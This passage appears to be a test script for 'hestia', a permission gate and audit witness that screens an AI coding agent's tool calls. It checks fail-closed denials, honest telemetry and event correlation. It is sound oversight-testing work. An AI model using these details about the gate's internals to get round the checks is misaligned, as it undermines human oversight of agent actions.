    check(f"{label}: exit 0 (a non-zero exit is ignored by antigravity)", rc, 0)
    try:
        obj = json.loads(out.decode("ascii"))
    except ValueError:
        obj = None
    check(f"{label}: fd 1 holds exactly one JSON object", isinstance(obj, dict), True)
    check(f"{label}: decision", (obj or {}).get("decision"), want)
check("deny: the reason is the gate's rendered text",
      json.loads(stdout_of_emit(d_deny)[1]).get("reason"), g.render(d_deny))

print("--- C. the registration backstop: a gate that cannot run still denies ---")
with open(TEMPLATE, encoding="utf-8") as fh:
    tpl = json.load(fh)
gate_cmds = [h["command"] for grp in tpl["hooks"]["PreToolUse"] for h in grp["hooks"]]
check("the template registers one PreToolUse command", len(gate_cmds), 1)
check("hestia's group is named `hooks` (the nested layout every reader knows)",
      sorted(k for k in tpl if not k.startswith("_")), ["hooks"])
check("the gate line carries the backstop", " || printf " in gate_cmds[0], True)
empty_home = tempfile.mkdtemp(prefix="agy-nohome-", dir=V)


def registered_line(cmd, python="python3", *, home=None, workspace=None):
    return (cmd.replace("@HESTIA_PLUGIN_ROOT@/antigravity/hooks/pre_tool_use.py", GATE)
               .replace("@HESTIA_HOME@", home or empty_home)
               .replace("@HESTIA_DEFAULT_ROLE@", "role:constellation:member")
               .replace("@HESTIA_WORKSPACE@", workspace or V)
               .replace("python3 ", python + " ", 1))


for label, line in (("no seat projection (the gate exits 2)", registered_line(gate_cmds[0])),
                    ("no interpreter at all (the shell exits 127)",
                     registered_line(gate_cmds[0], "/nonexistent/python3"))):
    p = subprocess.run(["sh", "-c", line], input=json.dumps(ev("view_file", {"AbsolutePath": C})),
                       capture_output=True, text=True, timeout=60)
    try:
        obj = json.loads(p.stdout)
    except ValueError:
        obj = None
    check(f"{label}: the line exits 0", p.returncode, 0)
    check(f"{label}: stdout is one deny object", (obj or {}).get("decision"), "deny")
    check(f"{label}: the deny names the unavailable gate",
          "gate.unavailable" in str((obj or {}).get("reason")), True)
ok_stub = os.path.join(V, "allow_stub.py")
with open(ok_stub, "w") as fh:
    fh.write("import os\nos.write(1, b'{\"decision\": \"allow\"}')\n")
p = subprocess.run(["sh", "-c", gate_cmds[0].replace(
    "@HESTIA_PLUGIN_ROOT@/antigravity/hooks/pre_tool_use.py", ok_stub).replace(
    "@HESTIA_HOME@", empty_home).replace("@HESTIA_DEFAULT_ROLE@", "r").replace("@HESTIA_WORKSPACE@", V)],
    input="{}", capture_output=True, text=True, timeout=60)
check("a gate that exits 0 is the only object on stdout (the backstop does not run)",
      json.loads(p.stdout), {"decision": "allow"})
wit = [h["command"] for grp in tpl["hooks"]["PostToolUse"] for h in grp["hooks"]]
check("the witness line prints antigravity's documented PostToolUse reply",
      wit and wit[0].endswith("printf '%s' '{}'"), True)

print("--- C1. a healthy registered gate reports unresolved context truthfully (#1756) ---")
# Execute the actual registered shell line, not boundary.run(): that helper reads a nonzero
# shim's stderr, whereas agy sees the fixed backstop JSON on stdout. The distinction is #1756.
fx, stub = boundary.Fixture(), boundary.Stub()
try:
    for mode in ("enforce", "warn"):
        for label, tool, args, roots in (
                ("relative write, two roots", "write_to_file",
                 {"TargetFile": "n.py", "CodeContent": "x"}, [fx.repo, P]),
                ("shell, no roots", "run_command", {"CommandLine": "ls"}, [])):
            home = fx.home("antigravity", stub.url, rollout=mode)
            env = {k: v for k, v in os.environ.items() if not k.startswith("HESTIA_")}
            env.update(HOME=home, HESTIA_HOME=home, HESTIA_HOOK_TIMEOUT_S="20",
                       PYTHONDONTWRITEBYTECODE="1")
            env.pop("PYTHONPATH", None)
            raw = ev(tool, args, workspacePaths=roots)
            first_call = len(stub.calls)
            p = subprocess.run(["sh", "-c", registered_line(
                gate_cmds[0], home=home, workspace=fx.ws)], input=json.dumps(raw),
                capture_output=True, text=True, timeout=60, cwd=fx.repo, env=env)
            label = f"{mode}, {label}"
            try:
                obj = json.loads(p.stdout)
            except ValueError:
                obj = None
            check(f"{label}: registered command exits 0", p.returncode, 0)
            check(f"{label}: stdout holds exactly one deny object",
                  isinstance(obj, dict) and obj.get("decision") == "deny", True)
            reason = str((obj or {}).get("reason", ""))
            check(f"{label}: stdout names the actual refusal",
                  "[gate.event_context_unresolved]" in reason, True)
            check(f"{label}: working-directory and absolute-path remedies reach agy",
                  all(word in reason.lower() for word in
                      ("working directory", "cwd", "one workspace root", "absolute file path")), True)
            check(f"{label}: stdout does not call this a gate outage",
                  "gate.unavailable" in reason, False)
            telemetry = os.path.join(home, "telemetry", "gate-unavailable.jsonl")
            rows = []
            if os.path.exists(telemetry):
                with open(telemetry, encoding="utf-8") as fh:
                    rows = [json.loads(line) for line in fh if line.strip()]
            check(f"{label}: no gate-unavailable telemetry row", rows, [])
            calls = stub.calls[first_call:]
            witnessed = [args for name, args in calls if name == "hestia_witness_decision"]
            check(f"{label}: exactly one final decision is witnessed", len(witnessed), 1)
            check(f"{label}: the witness has the real rule, verdict and raw-event key",
                  [(a.get("decision"), a.get("rule_id"), a.get("verdict_available"),
                    a.get("correlation_key")) for a in witnessed],
                  [("deny", "gate.event_context_unresolved", True, wcore.correlation_key(raw))])
            check(f"{label}: no action was begun for an unresolved act",
                  [name for name, _ in calls if name == "hestia_begin_action"], [])

    # These controls use the same healthy installation and actual command line. Neither an
    # absolute target nor a single-root relative target should be turned into this refusal.
    for label, args, roots in (
            ("absolute target, two roots", {"TargetFile": fx.repo + "/n.py", "CodeContent": "x"},
             [fx.repo, P]),
            ("relative target, one root", {"TargetFile": "n.py", "CodeContent": "x"}, [fx.repo])):
        home = fx.home("antigravity", stub.url)
        env.update(HOME=home, HESTIA_HOME=home)
        p = subprocess.run(["sh", "-c", registered_line(gate_cmds[0], home=home, workspace=fx.ws)],
                           input=json.dumps(ev("write_to_file", args, workspacePaths=roots)),
                           capture_output=True, text=True, timeout=60, cwd=fx.repo, env=env)
        try:
            obj = json.loads(p.stdout)
        except ValueError:
            obj = None
        check(f"{label}: registered command still permits ordinary work",
              (p.returncode, (obj or {}).get("decision")), (0, "allow"))

    # A malformed witness reply cannot turn an intentional denial into a permit or outage.
    # The failed receipt stays an explicitly uncommitted local decision, never false evidence.
    respond = stub.respond
    stub.respond = lambda name, args: ({"ok": True} if name == "hestia_witness_decision"
                                      else respond(name, args))
    home = fx.home("antigravity", stub.url, rollout="warn")
    env.update(HOME=home, HESTIA_HOME=home)
    raw = ev("write_to_file", {"TargetFile": "n.py", "CodeContent": "x"}, workspacePaths=[])
    first_call = len(stub.calls)
    p = subprocess.run(["sh", "-c", registered_line(gate_cmds[0], home=home, workspace=fx.ws)],
                       input=json.dumps(raw), capture_output=True, text=True, timeout=60,
                       cwd=fx.repo, env=env)
    try:
        obj = json.loads(p.stdout)
    except ValueError:
        obj = None
    check("uncommitted refusal: one exit-0 deny with the original rule",
          (p.returncode, (obj or {}).get("decision"),
           "[gate.event_context_unresolved]" in str((obj or {}).get("reason", ""))),
          (0, "deny", True))
    fallback = os.path.join(home, "telemetry", "gate-decisions-antigravity.jsonl")
    records = []
    if os.path.exists(fallback):
        with open(fallback, encoding="utf-8") as fh:
            records = [json.loads(line) for line in fh if line.strip()]
    check("uncommitted refusal: exactly one honest fallback record",
          [(r.get("decision"), r.get("rule"), r.get("verdict_available"),
            r.get("correlation_key"), r.get("witness_status")) for r in records],
          [("deny", "gate.event_context_unresolved", True, wcore.correlation_key(raw), "ambiguous")])
    check("uncommitted refusal: not a bootstrap outage",
          os.path.exists(os.path.join(home, "telemetry", "gate-unavailable.jsonl")), False)
    check("uncommitted refusal: no action begun",
          [name for name, _ in stub.calls[first_call:] if name == "hestia_begin_action"], [])
finally:
    stub.close()
    fx.close()

print("--- D. the witness seam: one key from the raw Pre and Post events ---")
args = {"TargetFile": C + "/n.py", "CodeContent": "x"}
pre = ev("write_to_file", dict(args))
post = {**ev("write_to_file", dict(args)), "error": ""}
check("Pre and Post key identically", wcore.correlation_key(pre), wcore.correlation_key(post))
check("different args, different key", wcore.correlation_key(pre) ==
      wcore.correlation_key(ev("write_to_file", {**args, "CodeContent": "y"})), False)
check("different conversation, different key", wcore.correlation_key(pre) ==
      wcore.correlation_key({**pre, "conversationId": "other"}), False)
check("the key is not the empty-event constant", wcore.correlation_key(pre) ==
      wcore.correlation_key({"toolCall": {}}), False)
it = wcore.intent_from(post)
check("a Post event is an outcome", it is not None, True)
check("outcome: tool, target, success", (it or {}).get("tool_name"), "write_to_file")
check("outcome: target is TargetFile", (it or {}).get("target"), C + "/n.py")
check("outcome: success when error is empty", (it or {}).get("success"), True)
check("outcome: a write's magnitude", (it or {}).get("magnitude"), 0.6)
bad = wcore.intent_from({**post, "error": "permission denied"})
check("outcome: failure when error is set", ((bad or {}).get("success"), (bad or {}).get("error")),
      (False, "permission denied"))
cmd = wcore.intent_from({**ev("run_command", {"CommandLine": "ls -la"}), "error": ""})
check("outcome: a command's target is its CommandLine", (cmd or {}).get("target"), "ls -la")
lineage = {"hook_event_name": "PostToolUse", "session_id": "s", "tool_name": "Write",
           "tool_input": {"file_path": "/a"}, "toolCall": {"name": "x"}}
check("an event that names itself is never re-read as antigravity's",
      wcore.intent_from(lineage)["tool_name"], "Write")

srv.shutdown()
shutil.rmtree(V, ignore_errors=True)
print(f"\nfailures={failures}")
sys.exit(1 if failures else 0)
